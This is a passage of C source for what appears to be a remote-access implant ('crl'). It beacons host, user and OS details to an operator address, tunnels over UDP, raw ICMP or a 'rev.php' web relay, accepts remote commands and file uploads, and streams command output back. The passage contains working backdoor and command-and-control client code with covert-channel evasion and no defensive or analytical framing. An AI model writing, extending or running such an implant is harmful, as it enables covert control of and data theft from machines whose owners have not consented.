            int c = len < (int)sizeof(line) - 1 ? len : (int)sizeof(line) - 1;
            memcpy(line, f + HDR_LEN, (size_t)c);
            line[c] = 0;
            if (!(flags & F_START) && !strncmp(line, "put ", 4)) {
                cmd_put(line + 4);
            } else if (g_busy) {
                if (g_pend_n < 8) {
                    memcpy(g_pend[g_pend_n], line, (size_t)c + 1);
                    g_pend_n++;
                }
            } else {
                g_busy = 1;
                dispatch(line);
                g_busy = 0;
            }
        }
        break;
    }
    rxq_drain();
}

static void pump_streams(void)
{
    unsigned char tmp[1000];
    int sid, i, m;

    for (sid = 1; sid <= MAX_SID; sid++) {
        struct stream *st = g_streams[sid];
        if (!st)
            continue;
        for (i = 0; i < 8; i++) {
            m = ring_get(st, tmp, sizeof(tmp));
            if (!m)
                break;
            wait_slot();
            q_frame(T_STREAM, (unsigned char)sid, 0, tmp, m);
        }
        if (st->eof) {
            pthread_mutex_lock(&st->lk);
            m = st->len;
            pthread_mutex_unlock(&st->lk);
            if (!m) {
                q_frame(T_CLOSE, (unsigned char)sid, 0, NULL, 0);
                g_streams[sid] = NULL;
                stream_stop(st);
                free(st);
            }
        }
    }
    if (g_web_mode)
        web_flush();
}
static void pump_rx_once(void)
{
    int guard = 0;

    if (g_web_mode)
        return;
    if (g_icmp_mode) {
        while (guard++ < 200) {
            unsigned char pkt[2048];
            ssize_t rn = recv(g_icmp, pkt, sizeof(pkt), 0);
            int ihl, n;
            unsigned char *f;

            if (rn <= 0)
                return;
            ihl = (pkt[0] & 0x0F) * 4;
            f = pkt + ihl + 8;
            n = (int)rn - ihl - 8;
            if (n <= HDR_LEN || pkt[ihl] != 0 || pkt[ihl + 4] != 0x52 ||
                pkt[ihl + 5] != 0x43)
                continue;
            {
                int off = 0;
                while (off + HDR_LEN <= n) {
                    int fl = (f[off + 13] << 8) | f[off + 14];
                    if (off + HDR_LEN + fl > n)
                        break;
                    handle(f + off, HDR_LEN + fl);
                    off += HDR_LEN + fl;
                }
            }
        }
        return;
    }
    while (guard++ < 64) {
        unsigned char buf[FRAME_MAX];
        ssize_t rn = recv(g_sock, buf, sizeof(buf), 0);
        if (rn <= 0)
            return;
        handle(buf, (int)rn);
    }
}

int main(int argc, char **argv)
{
    const char *host = NULL;
    char meta[512], hostname[256] = "?", user[128] = "?";
    struct utsname un;
    unsigned char hello[1024];
    struct passwd *pw;
    int port = 443, hello_tries = HELLO_TRIES, n = 0, i;
    unsigned int seed;

    if (argc >= 4 && !strcmp(argv[1], "-w")) {
        g_web_mode = 1;
        if (!url_parse(argv[2])) {
            fprintf(stderr, "URL ungueltig (http://host/pfad/rev.php)\\n");
            return 1;
        }
        snprintf(g_web_key, sizeof(g_web_key), "%s", argv[3]);
    } else if (argc >= 3 && !strcmp(argv[1], "-i")) {
        g_icmp_mode = 1;
        host = argv[2];
    } else if (argc >= 2) {
        host = argv[1];
        if (argc >= 3) {
            port = atoi(argv[2]);
            if (port <= 0 || port > 65535)
                port = 443;
        }
    } else {
        fprintf(stderr, "crl <IP> [Port]   |   crl -i <IP>   |   crl -w <URL> <Key>\\n");
        return 1;
    }

    g_dbg = getenv("CR_DEBUG") != NULL;
    hello_tries = HELLO_LIMIT();
    signal(SIGPIPE, SIG_IGN);
    signal(SIGCHLD, SIG_IGN);
    memset(g_streams, 0, sizeof(g_streams));

    memset(&g_peer, 0, sizeof(g_peer));
    g_peer.sin_family = AF_INET;
    g_peer.sin_port = htons((unsigned short)port);
    if (host && inet_aton(host, &g_peer.sin_addr) != 1) {
        struct addrinfo hints, *res = NULL;
        memset(&hints, 0, sizeof(hints));
        hints.ai_family = AF_INET;
        hints.ai_socktype = SOCK_DGRAM;
        if (getaddrinfo(host, NULL, &hints, &res) != 0 || !res)
            return 1;
        memcpy(&g_peer, res->ai_addr, sizeof(g_peer));
        g_peer.sin_port = htons((unsigned short)port);
        freeaddrinfo(res);
    }

    if (g_icmp_mode) {
        int rcv = 1 << 20;
        g_icmp = socket(AF_INET, SOCK_RAW, IPPROTO_ICMP);
        if (g_icmp < 0) {
            perror("icmp-socket (root noetig)");
            return 1;
        }
        setsockopt(g_icmp, SOL_SOCKET, SO_RCVBUF, &rcv, sizeof(rcv));
        fcntl(g_icmp, F_SETFL, O_NONBLOCK);
    } else if (!g_web_mode) {
        g_sock = socket(AF_INET, SOCK_DGRAM, 0);
        if (g_sock < 0)
            return 1;
        fcntl(g_sock, F_SETFL, O_NONBLOCK);
        connect(g_sock, (struct sockaddr *)&g_peer, sizeof(g_peer));
    }

    seed = (unsigned int)now_ms() ^ ((unsigned int)getpid() * 2654435761u);
    for (i = 0; i < 4; i++) {
        seed = seed * 1103515245u + 12345u;
        g_cid[i] = (unsigned char)(seed >> 16);
    }
    if (!g_cid[0])
        g_cid[0] = 1;
    if (g_web_mode)
        snprintf(g_web_sid, sizeof(g_web_sid), "%02x%02x%02x%02x",
                 g_cid[0], g_cid[1], g_cid[2], g_cid[3]);

    gethostname(hostname, sizeof(hostname));
    if ((pw = getpwuid(getuid())))
        snprintf(user, sizeof(user), "%s", pw->pw_name);
    if (uname(&un) == 0)
        snprintf(meta, sizeof(meta), "%s %s", un.sysname, un.release);
    else
        snprintf(meta, sizeof(meta), "linux");

    hello[n++] = VERSION;
    memcpy(hello + n, g_cid, 4);
    n += 4;
    n += snprintf((char *)hello + n, sizeof(hello) - (size_t)n, "%s", hostname) + 1;
    n += snprintf((char *)hello + n, sizeof(hello) - (size_t)n, "%s", user) + 1;
    n += snprintf((char *)hello + n, sizeof(hello) - (size_t)n, "%s", meta) + 1;
    n += snprintf((char *)hello + n, sizeof(hello) - (size_t)n, "%s",
                  sizeof(void *) == 8 ? "x86_64" : "i686") + 1;

    g_seq = 1;
    g_expect = 1;
    g_next_hello = now_ms();
    g_next_ping = now_ms();

    while (!g_die) {
        if (g_dbg)
            fprintf(stderr, "LOOP web=%d conn=%d wlen=%d\n", g_web_mode, g_connected, g_wlen);
        fd_set rf;
        struct timeval tv;
        unsigned long t = now_ms();
        int maxfd = 0, rc;

        if (!g_connected && (long)(t - g_next_hello) >= 0) {
            if (!hello_tries--)
                break;
            q_frame(T_HELLO, 0, 0, hello, n);
            g_next_hello = t + HELLO_MS;
        }
        if (g_connected) {
            if ((unsigned long)(t - g_last_pong) > DEAD_MS) {
                g_connected = 0;
                g_ob_count = 0;
                hello_tries = HELLO_LIMIT();
                g_next_hello = t;
            } else if (g_sleep_until <= t && (long)(t - g_next_ping) >= 0) {
                q_frame(T_PING, 0, 0, NULL, 0);
                g_next_ping = t + (g_icmp_mode ? 600 : PING_MS);
            }
        }

        if (g_web_mode) {
            int pr;
            web_flush();
            pr = web_poll();
            q_transmit();
            web_flush();
            if (pr < 0)
                usleep(250000);            /* Webspace weg (503): nicht heizen */
        } else {
            FD_ZERO(&rf);
            if (g_icmp_mode) {
                FD_SET(g_icmp, &rf);
                maxfd = g_icmp;
            } else {
                FD_SET(g_sock, &rf);
                maxfd = g_sock;
            }
            for (i = 1; i <= MAX_SID; i++) {
                if (g_streams[i] && !g_streams[i]->eof) {
                    FD_SET(g_streams[i]->fd, &rf);
                    if (g_streams[i]->fd > maxfd)
                        maxfd = g_streams[i]->fd;
                }
            }
            tv.tv_sec = 0;
            tv.tv_usec = 15000;
            rc = select(maxfd + 1, &rf, NULL, NULL, &tv);
            if (rc > 0)
                pump_rx_once();
            q_transmit();
        }
        pump_streams();
        while (g_pend_n) {
            char tmp[4096];
            memcpy(tmp, g_pend[0], sizeof(tmp));
            memmove(g_pend[0], g_pend[1], sizeof(g_pend[0]) * (size_t)(g_pend_n - 1));
            g_pend_n--;
            g_busy = 1;
            dispatch(tmp);
            g_busy = 0;
        }
    }

    {
        unsigned char f[FRAME_MAX];
        for (i = 0; i < 3; i++) {
            int fl = frame_make(f, T_BYE, 0, 0, g_seq++, g_expect, NULL, 0);
            t_send(f, fl);
            usleep(60000);
        }
    }
    for (i = 1; i <= MAX_SID; i++) {
        if (!g_streams[i])
            continue;
        stream_stop(g_streams[i]);
        free(g_streams[i]);
        g_streams[i] = NULL;
    }
    if (g_sock >= 0)
        close(g_sock);
    if (g_icmp >= 0)
        close(g_icmp);
    return 0;
}

